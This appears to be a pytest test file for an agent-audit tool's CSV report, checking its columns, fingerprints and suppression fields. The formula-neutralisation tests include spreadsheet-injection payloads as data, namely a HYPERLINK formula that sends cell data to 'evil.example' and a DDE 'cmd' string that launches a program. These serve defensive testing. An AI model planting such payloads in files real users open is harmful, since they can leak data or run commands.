"""`aak scan --format csv`: one row per finding, safe to open in a spreadsheet (output/csv_report.py)."""

from __future__ import annotations

import csv
import io
import json
from pathlib import Path

import pytest

from agent_audit_kit.engine import run_scan
from agent_audit_kit.models import ScanResult, Severity, Suppression
from agent_audit_kit.output import csv_report, sarif
from agent_audit_kit.sarif.fingerprints import LineCache
from agent_audit_kit.scanners._helpers import make_finding

REPO = Path(__file__).resolve().parent.parent
EXAMPLES = REPO / "examples" / "vulnerable-configs"

#: The header, pinned: a column is only ever appended.
HEADER = [
    "severity", "rule_id", "title", "category", "file_path", "line", "evidence", "remediation", "help_uri",
    "cve_references", "owasp_mcp", "owasp_agentic", "owasp_ast", "fingerprint", "original_severity",
    "suppressed", "suppression_reason", "suppression_expires",
    "atlas", "owasp_llm", "cosai_mcp", "nist_ai_600_1", "maestro",
]


def _rows(text: str) -> list[dict[str, str]]:
    reader = csv.reader(io.StringIO(text, newline=""))
    header = next(reader)
    assert header == HEADER
    raw = list(reader)
    assert all(len(row) == len(header) for row in raw)
    return [dict(zip(header, row)) for row in raw]


def test_the_header_is_pinned() -> None:
    assert list(csv_report.COLUMNS) == HEADER
    assert csv_report.format_results(ScanResult()) == ",".join(HEADER) + "\n"


def test_the_examples_round_trip_through_csv_reader() -> None:
    result = run_scan(EXAMPLES)
    text = csv_report.format_results(result, project_root=EXAMPLES)
    rows = _rows(text)
    reported = result.findings_at_or_above(Severity.LOW)
    assert len(rows) == len(reported)
    assert sorted((r["rule_id"], r["file_path"], r["line"]) for r in rows) == sorted(
        (f.rule_id, f.file_path, str(f.line_number or "")) for f in reported
    )
    assert all(len(r) == len(HEADER) for r in rows)
    first = rows[0]
    assert first["severity"] == "critical" and first["suppressed"] == "false"
    assert first["help_uri"] == f"https://sattyamjjain.github.io/agent-audit-kit/docs/rules/{first['rule_id']}/"


def test_lists_are_joined_with_semicolons() -> None:
    from agent_audit_kit.rules.builtin import RULES

    rule_id = next(r for r, rule in RULES.items() if len(rule.cve_references) >= 2)
    finding = make_finding(rule_id, "package.json", "x", 1)
    [row] = _rows(csv_report.format_results(ScanResult(findings=[finding])))
    assert row["cve_references"] == ";".join(finding.cve_references)


@pytest.mark.parametrize(
    "cell",
    ["=1+1", "+1", "-2", "@SUM(A1)", "\t=1", "\r=1", "\n=1", "＝1", "＋1", "－1", "＠x", "  =1",
     "=HYPERLINK(\"https://evil.example/?\"&A1,\"click\")", "-- api-key ***"],
)
def test_a_cell_a_spreadsheet_would_run_gets_a_leading_quote(cell: str) -> None:
    assert csv_report.neutralise(cell) == "'" + cell


@pytest.mark.parametrize("cell", ["", "a=b", "AAK-MCP-001", "critical", ".mcp.json", "x - y", "1"])
def test_other_cells_are_unchanged(cell: str) -> None:
    assert csv_report.neutralise(cell) == cell


def test_planted_formulas_in_evidence_and_path_are_neutralised() -> None:
    finding = make_finding("AAK-TRANSPORT-001", "=cmd|'/C calc'!A0", "=HYPERLINK(\"http://x\",\"y\")", 3)
    text = csv_report.format_results(ScanResult(findings=[finding]))
    [row] = _rows(text)
    assert row["evidence"] == "'=HYPERLINK(\"http://x\",\"y\")"
    assert row["file_path"] == "'=cmd|'/C calc'!A0"
    for line in text.splitlines()[1:]:
        for cell in next(csv.reader([line])):
            assert cell[:1] not in csv_report.FORMULA_TRIGGERS


def test_the_fingerprint_is_sarifs_primary_location_line_hash(tmp_path: Path) -> None:
    (tmp_path / ".mcp.json").write_text(
        json.dumps({"mcpServers": {"remote": {"url": "http://mcp.example.com/sse"}}}, indent=2), encoding="utf-8",
    )
    result = run_scan(tmp_path)
    assert result.findings
    cache = LineCache(tmp_path)
    rows = _rows(csv_report.format_results(result, project_root=tmp_path, line_cache=cache))
    doc = json.loads(sarif.format_results(result, project_root=tmp_path, line_cache=cache))
    by_location = {
        (r["ruleId"], r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"],
         str(r["locations"][0]["physicalLocation"].get("region", {}).get("startLine", ""))):
        r["partialFingerprints"]["primaryLocationLineHash"]
        for r in doc["runs"][0]["results"]
    }
    assert rows
    for row in rows:
        assert row["fingerprint"] == by_location[(row["rule_id"], row["file_path"], row["line"])]


def test_suppressed_findings_follow_with_what_accepted_them() -> None:
    open_finding = make_finding("AAK-MCP-005", ".mcp.json", "npx x", 4)
    waived = make_finding("AAK-TRANSPORT-001", ".mcp.json", "x", 2)
    waived.suppression = Suppression(
        "waiver", "accepted", "lab server", ".agent-audit-kit.yml waivers[0]", owner="bob", expires="2027-03-01",
    )
    expired = make_finding("AAK-SECRET-004", ".env", "k", 1)
    expired.suppression = Suppression(
        "waiver", "rejected", "old", ".agent-audit-kit.yml waivers[1]", owner="eve", expires="2026-01-01",
    )
    rows = _rows(csv_report.format_results(ScanResult(findings=[open_finding, expired], suppressed=[waived])))
    assert [(r["rule_id"], r["suppressed"]) for r in rows] == [
        ("AAK-SECRET-004", "false"), ("AAK-MCP-005", "false"), ("AAK-TRANSPORT-001", "true"),
    ]
    assert rows[2]["suppression_reason"] == "waived by bob until 2027-03-01: lab server"
    assert rows[2]["suppression_expires"] == "2027-03-01"
    assert rows[0]["suppression_reason"].startswith("waiver expired, finding open again: waived by eve")
    assert rows[1]["suppression_reason"] == rows[1]["suppression_expires"] == ""


def test_the_severity_floor_applies_but_run_records_stay() -> None:
    findings = [
        make_finding("AAK-TRANSPORT-001", ".mcp.json", "x", 2),
        make_finding("AAK-MCP-005", ".mcp.json", "y", 3),
        make_finding("AAK-INTERNAL-SCANNER-FAIL", "<scanner>", "scanner='x' error=E: boom"),
    ]
    rows = _rows(csv_report.format_results(ScanResult(findings=findings), Severity.HIGH))
    assert [r["rule_id"] for r in rows] == ["AAK-TRANSPORT-001", "AAK-INTERNAL-SCANNER-FAIL"]


def test_original_severity_is_read_when_a_finding_carries_one() -> None:
    finding = make_finding("AAK-TRANSPORT-001", ".mcp.json", "x", 2)
    [row] = _rows(csv_report.format_results(ScanResult(findings=[finding])))
    assert row["original_severity"] == ""
    object.__setattr__(finding, "original_severity", Severity.HIGH)
    [row] = _rows(csv_report.format_results(ScanResult(findings=[finding])))
    assert row["original_severity"] == "high"


def test_a_custom_rule_finding_is_a_row_with_its_rules_title_and_page(tmp_path: Path) -> None:
    from _custom_findings import CUSTOM_PAGE, CUSTOM_TITLES, CUSTOM_WITH_PAGE, CUSTOM_WITHOUT_PAGE, custom_scan

    with custom_scan(tmp_path) as (root, result):
        rows = _rows(csv_report.format_results(result, project_root=root))
    by_rule = {r["rule_id"]: r for r in rows}
    assert set(by_rule) == {CUSTOM_WITH_PAGE, CUSTOM_WITHOUT_PAGE}
    assert (by_rule[CUSTOM_WITH_PAGE]["title"], by_rule[CUSTOM_WITH_PAGE]["help_uri"]) == (
        CUSTOM_TITLES[CUSTOM_WITH_PAGE], CUSTOM_PAGE)
    assert (by_rule[CUSTOM_WITHOUT_PAGE]["title"], by_rule[CUSTOM_WITHOUT_PAGE]["help_uri"]) == (
        CUSTOM_TITLES[CUSTOM_WITHOUT_PAGE], "")
